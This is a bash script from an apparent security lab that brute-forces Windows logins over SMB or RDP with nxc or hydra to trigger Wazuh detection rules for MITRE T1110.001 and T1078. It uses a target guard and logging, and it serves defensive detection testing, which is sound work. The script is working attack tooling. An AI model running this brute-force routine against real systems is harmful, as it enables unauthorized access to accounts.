#!/usr/bin/env bash
# Attack 1b - Windows password guessing over SMB or RDP (T1110.001) + success (T1078)
# Target: Windows endpoint  -> expected Wazuh rules 100110 (R03) then 100111 (R04)
#
# SMB (default) is the most reliable way to generate 4625 events with the source IP
# filled in. RDP with NLA also works but hydra's rdp module is slower and flaky.
#
# Usage: ./03-windows-bruteforce.sh <run-number> '<real lab password>' [smb|rdp]
set -euo pipefail
source "$(dirname "$0")/lab.env"
RUN="${1:-1}"
REAL_PASS="${2:-}"
PROTO="${3:-smb}"
TARGET="${4:-$WIN_IP}"
WRONG=${WRONG:-20}
guard_target "$TARGET"

WL="$(mktemp)"
for i in $(seq 1 "$WRONG"); do echo "WrongPass${i}!"; done > "$WL"
[ -n "$REAL_PASS" ] && echo "$REAL_PASS" >> "$WL"
RULES="100110"; [ -n "$REAL_PASS" ] && RULES="100110;100111"
log_attack "T02-run${RUN}" "Windows ${PROTO} brute force" "T1110.001" "$RULES" "win10-endpoint" "${WRONG} guesses via ${PROTO}"

case "$PROTO" in
  smb)
    if command -v nxc >/dev/null; then
      nxc smb "$TARGET" -u "$WIN_USER" -p "$WL" --continue-on-success || true
    else
      hydra -l "$WIN_USER" -P "$WL" -t 1 -V "smb2://${TARGET}" || true
    fi ;;
  rdp)
    hydra -l "$WIN_USER" -P "$WL" -t 1 -W 3 -V "rdp://${TARGET}" || true ;;
  *) echo "protocol must be smb or rdp"; exit 1 ;;
esac
rm -f "$WL"
echo "[+] Done. Expect rule 100110, then 100111 if the last password was correct."
echo "    On Windows: Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625} -MaxEvents 5 | fl TimeCreated,Message"
